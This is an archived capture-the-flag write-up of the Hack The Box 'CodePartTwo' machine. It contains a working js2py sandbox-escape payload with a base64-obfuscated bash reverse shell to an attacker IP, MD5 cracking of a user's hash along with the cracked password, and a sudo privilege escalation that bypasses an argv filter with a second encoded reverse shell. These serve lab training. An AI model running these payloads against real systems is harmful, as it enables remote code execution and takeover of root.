---
title: CodePartTwo HTB
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/08/09/codeparttwo-htb
published_at: '2026-08-09'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: CodePartTwo HTB Task1 How many open TCP …
license: 版权归原作者所有
content_hash: sha256:954bea6bd197a1d1f35fea4994fb617dc29bc72c83471fdfb1f111fce8dbaa78
---

> **原文标题**：CodePartTwo HTB
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/08/09/codeparttwo-htb>
> **发布日期**：2026-08-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年8月9日2026年8月9日[靶场渗透](https://grrchmy.cn/category/%e9%9d%b6%e5%9c%ba%e6%b8%97%e9%80%8f/)

# CodePartTwo HTB

## Task1

How many open TCP ports are listening on CodePartTwo?

![image-20260809152421457](./images/02.webp)

2.

## Task2

What is the version of the js2py library being used by the application?

Detila infomation scaning:

```bash
sudo nmap -sV -sC -sT -O -p22,8000,90  10.129.21.109
```

![image-20260809152812176](./images/03.webp)

ssh remote server and http server ,8000 port has title shows “CodePartTwo”

The os version is linux 4.15-5.19。

See the vulun scaning :

```bash
sudo nmap --script=vuln -p22,8000 10.129.21.109
```

spending a few time.

the UDP scan:

```bash
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-09 03:41 EDT
Nmap scan report for 10.129.232.59
Host is up (0.26s latency).
Not shown: 99 closed udp ports (port-unreach)
PORT   STATE         SERVICE
68/udp open|filtered dhcpc
```

dhcpc server is ip server。

get the resource code:

![image-20260809154347982](./images/04.webp)

![image-20260809154452441](./images/05.webp)

the verion of jswpy is 0.74

## Task3

Which CVE number corresponds to the sandbox escape vulnerability in js2py that the application uses.

![image-20260809154816538](./images/06.webp)

we can search the key words in webbroser,the CVE should be CVE-2024-28397

## Task4

What is the name of the database used by the application?

![image-20260809155921951](./images/07.webp)

users.db

## Task5

What is the recovered password for the user marco?

打开网页，注册，然后运行CVE出发逃逸：

[CVE-2024-28397-js2py-Sandbox-Escape/poc.py at main · Marven11/CVE-2024-28397-js2py-Sandbox-Escape](https://github.com/Marven11/CVE-2024-28397-js2py-Sandbox-Escape/blob/main/poc.py)

我使用penelope来进行反弹shell管理：

这是反弹shell的js代码，本质和CVE的proof相差不多：

```bash
var hacked = Object.getOwnPropertyNames({});
var bymarve = hacked.__getattribute__;
var n11 = bymarve("__getattribute__");
var obj = n11("__class__").__base__;

function findPopen(o) {
    var subs = o.__subclasses__();
    for (var i in subs) {
        try {
            var item = subs[i];
            // solo chequea si tiene atributos de módulo y nombre
            if (item && item.__module__ && item.__name__) {
                if (item.__module__ == "subprocess" && item.__name__ == "Popen") {
                    return item;
                }
            }
            if (item && item.__name__ != "type") {
                var result = findPopen(item);
                if (result) return result;
            }
        } catch(e) {
            // ignorar errores de acceso
            continue;
        }
    }
    return null;
}

var Popen = findPopen(obj);

if (Popen) {
    var cmd = "printf KGJhc2ggPiYgL2Rldi90Y3AvMTAuMTAuMTUuMTM3LzQ0NDQgMD4mMSkgJg==|base64 -d|bash";
    var out = Popen(cmd, -1, null, -1, -1, -1, null, null, true).communicate();
    console.log(out);
} else {
    console.log("Popen no encontrado");
}
```

![image-20260809175946587](./images/08.webp)

之后查看/app/instance/users.db，发现marcon的hash：

```bash
app@codeparttwo:~/app$ cd instance
app@codeparttwo:~/app/instance$ ls
users.db
app@codeparttwo:~/app/instance$ strings users.db
SQLite format 3
Wtablecode_snippetcode_snippet
CREATE TABLE code_snippet (
    id INTEGER NOT NULL,
    user_id INTEGER NOT NULL,
    code TEXT NOT NULL,
    PRIMARY KEY (id),
    FOREIGN KEY(user_id) REFERENCES user (id)
Ctableuseruser
CREATE TABLE user (
    id INTEGER NOT NULL,
    username VARCHAR(80) NOT NULL,
    password_hash VARCHAR(128) NOT NULL,
    PRIMARY KEY (id),
    UNIQUE (username)
indexsqlite_autoindex_user_1user
Mappa97588c0e2fa3a024876339e27aeb42e)
Mmarco649c9d65a206a75f5abe509fe128bce5
    marco
```

用john字典枚举破击：

```bash
┌──(qingshu㉿localhost)-[~]
└─$ cat todo.hash
649c9d65a206a75f5abe509fe128bce5

┌──(qingshu㉿localhost)-[~]
└─$ john todo.hash --wordlist=/usr/share/wordlists/rockyou.txt --format=Raw-MD5
Using default input encoding: UTF-8
Loaded 1 password hash (Raw-MD5 [MD5 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=12
Press 'q' or Ctrl-C to abort, almost any other key for status
sweetangelbabylove (?)
1g 0:00:00:00 DONE (2026-08-09 17:55) 5.000g/s 17243Kp/s 17243Kc/s 17243KC/s sweetbabygyal..sweetali786
Use the "--show --format=Raw-MD5" options to display all of the cracked passwords reliably
Session completed.

┌──(qingshu㉿localhost)-[~]
└─$
```

要指定–format=Raw-MD5

```bash
sweetangelbabylove
```

```bash
app@codeparttwo:/home$ ls
app  marco
app@codeparttwo:/home$ su marco
Password:
su: Authentication failure
app@codeparttwo:/home$ su marco
Password:
marco@codeparttwo:/home$ whoami
marco
marco@codeparttwo:/home$ pwd
/home
marco@codeparttwo:/home$ cd marco
marco@codeparttwo:~$ ls
backups  npbackup.conf  user.txt
marco@codeparttwo:~$
```

查看一下权限;

```bash
sudo -l
marco@codeparttwo:~$ sudo -l
Matching Defaults entries for marco on codeparttwo:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User marco may run the following commands on codeparttwo:
    (ALL : ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

npbackup-cli可以不用密码运行，去搜：

[npbackup-cli-priv-escalation/README.MD at main · AliElKhatteb/npbackup-cli-priv-escalation](https://github.com/AliElKhatteb/npbackup-cli-priv-escalation/blob/main/README.MD)

![image-20260809192651463](./images/09.webp)

但是并没有写入权限。

```bash
marco@codeparttwo:~$ cat /usr/local/bin/npbackup-cli
#!/usr/bin/python3
# -*- coding: utf-8 -*-
import re
import sys
from npbackup.__main__ import main
if __name__ == '__main__':
    # Block restricted flag
    if '--external-backend-binary' in sys.argv:
        print("Error: '--external-backend-binary' flag is restricted for use.")
        sys.exit(1)

    sys.argv[0] = re.sub(r'(-script\.pyw|\.exe)?$', '', sys.argv[0])
    sys.exit(main())
```

特意过滤–external-backend-binary

可用**用 `=` 连接形式**（sys.argv 里的元素变成 `--external-backend-binary=/tmp/evil`，不等于被禁的字符串，检查直接失效）

引入然后执行我们的脚本，这样拿到root，查看帮助：

```bash
marco@codeparttwo:~$ /usr/local/bin/npbackup-cli -h
usage: npbackup-cli [-h] [-c CONFIG_FILE] [--repo-name REPO_NAME] [--repo-group REPO_GROUP] [-b] [-f] [-r RESTORE] [-s] [--ls [LS]]
                    [--find FIND] [--forget FORGET] [--policy] [--housekeeping] [--quick-check] [--full-check] [--check CHECK]
                    [--prune [PRUNE]] [--prune-max] [--unlock] [--repair-index] [--repair-packs REPAIR_PACKS] [--repair-snapshots]
                    [--repair REPAIR] [--recover] [--list LIST] [--dump DUMP] [--stats [STATS]] [--raw RAW] [--init]
                    [--has-recent-snapshot] [--restore-includes RESTORE_INCLUDES] [--snapshot-id SNAPSHOT_ID] [--json] [--stdin]
                    [--stdin-filename STDIN_FILENAME] [-v] [-V] [--dry-run] [--no-cache] [--license] [--auto-upgrade]
                    [--log-file LOG_FILE] [--show-config] [--external-backend-binary EXTERNAL_BACKEND_BINARY]
                    [--group-operation GROUP_OPERATION] [--create-key CREATE_KEY]
                    [--create-backup-scheduled-task CREATE_BACKUP_SCHEDULED_TASK]
                    [--create-housekeeping-scheduled-task CREATE_HOUSEKEEPING_SCHEDULED_TASK] [--check-config-file]

Portable Network Backup Client This program is distributed under the GNU General Public License and comes with ABSOLUTELY NO
WARRANTY. This is free software, and you are welcome to redistribute it under certain conditions; Please type --license for more
info.

optional arguments:
  -h, --help            show this help message and exit
  -c CONFIG_FILE, --config-file CONFIG_FILE
                        Path to alternative configuration file (defaults to current dir/npbackup.conf)
  --repo-name REPO_NAME
                        Name of the repository to work with. Defaults to 'default'. This can also be a comma separated list of repo
                        names. Can accept special name '__all__' to work with all repositories.
  --repo-group REPO_GROUP
                        Comme separated list of groups to work with. Can accept special name '__all__' to work with all
                        repositories.
  -b, --backup          Run a backup
  -f, --force           Force running a backup regardless of existing backups age
  -r RESTORE, --restore RESTORE
                        Restore to path given by --restore, add --snapshot-id to specify a snapshot other than latest
  -s, --snapshots       Show current snapshots
  --ls [LS]             Show content given snapshot. When no snapshot id is given, latest is used
  --find FIND           Find full path of given file / directory
  --forget FORGET       Forget given snapshot (accepts comma separated list of snapshots)
  --policy              Apply retention policy to snapshots (forget snapshots)
  --housekeeping        Run --check quick, --policy and --prune in one go
  --quick-check         Deprecated in favor of --'check quick'. Quick check repository
  --full-check          Deprecated in favor of '--check full'. Full check repository (read all data)
  --check CHECK         Checks the repository. Valid arguments are 'quick' (metadata check) and 'full' (metadata + data check)
  --prune [PRUNE]       Prune data in repository, also accepts max parameter in order prune reclaiming maximum space
  --prune-max           Deprecated in favor of --prune max
  --unlock              Unlock repository
  --repair-index        Deprecated in favor of '--repair index'.Repair repo index
  --repair-packs REPAIR_PACKS
                        Deprecated in favor of '--repair packs'. Repair repo packs ids given by --repair-packs
  --repair-snapshots    Deprecated in favor of '--repair snapshots'.Repair repo snapshots
  --repair REPAIR       Repair the repository. Valid arguments are 'index', 'snapshots', or 'packs'
  --recover             Recover lost repo snapshots
  --list LIST           Show [blobs|packs|index|snapshots|keys|locks] objects
  --dump DUMP           Dump a specific file to stdout (full path given by --ls), use with --dump [file], add --snapshot-id to
                        specify a snapshot other than latest
  --stats [STATS]       Get repository statistics. If snapshot id is given, only snapshot statistics will be shown. You may also
                        pass "--mode raw-data" or "--mode debug" (with double quotes) to get full repo statistics
  --raw RAW             Run raw command against backend. Use with --raw "my raw backend command"
  --init                Manually initialize a repo (is done automatically on first backup)
  --has-recent-snapshot
                        Check if a recent snapshot exists
  --restore-includes RESTORE_INCLUDES
                        Restore only paths within include path, comma separated list accepted
  --snapshot-id SNAPSHOT_ID
                        Choose which snapshot to use. Defaults to latest
  --json                Run in JSON API mode. Nothing else than JSON will be printed to stdout
  --stdin               Backup using data from stdin input
  --stdin-filename STDIN_FILENAME
                        Alternate filename for stdin, defaults to 'stdin.data'
  -v, --verbose         Show verbose output
  -V, --version         Show program version
  --dry-run             Run operations in test mode, no actual modifications
  --no-cache            Run operations without cache
  --license             Show license
  --auto-upgrade        Auto upgrade NPBackup
  --log-file LOG_FILE   Optional path for logfile
  --show-config         Show full inherited configuration for current repo. Optionally you can set NPBACKUP_MANAGER_PASSWORD env
                        variable for more details.
  --external-backend-binary EXTERNAL_BACKEND_BINARY
                        Full path to alternative external backend binary
  --group-operation GROUP_OPERATION
                        Deprecated command to launch operations on multiple repositories. Not needed anymore. Replaced by --repo-
                        name x,y or --repo-group x,y
  --create-key CREATE_KEY
                        Create a new encryption key, requires a file path
  --create-backup-scheduled-task CREATE_BACKUP_SCHEDULED_TASK
                        Create a scheduled backup task, specify an argument interval via interval=minutes, or
                        hour=hour,minute=minute for a daily task
  --create-housekeeping-scheduled-task CREATE_HOUSEKEEPING_SCHEDULED_TASK
                        Create a scheduled housekeeping task, specify hour=hour,minute=minute for a daily task
  --check-config-file   Check if config file is valid
marco@codeparttwo:~$
```

```bash
sudo /usr/local/bin/npbackup-cli   --config /home/marco/npbackup.conf   --external-backend-binary=/home/marco/okk   -b --repo-name default
```

okk如下：

```bash
#!/bin/bash
printf KGJhc2ggPiYgL2Rldi90Y3AvMTAuMTAuMTUuMTM3LzU1NTUgMD4mMSkgJg==|base64 -d|bash
```

![image-20260809194426755](./images/10.webp)

```bash
root@codeparttwo:/home/marco# whoami
root
root@codeparttwo:/home/marco# pwd
/home/marco
root@codeparttwo:/home/marco# hostname
codeparttwo
root@codeparttwo:/home/marco# ip -br -4 a
lo               UNKNOWN        127.0.0.1/8
eth0             UP             10.129.232.59/16
```

![image-20260809194958060](./images/11.webp)

![image-20260809195407074](./images/12.webp)

## 总结

考察web渗透基本功，考察CVE脚本修改能力，考察对于新工具的快速掌握，反弹shell。

[CodePartTwo HTB](https://grrchmy.cn/2026/08/09/codeparttwo-htb/)
<https://grrchmy.cn/2026/08/09/codeparttwo-htb/>

作者
:   清屿

发布于
:   2026年8月9日

更新于
:   2026年8月9日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#HTB](https://grrchmy.cn/tag/htb/)
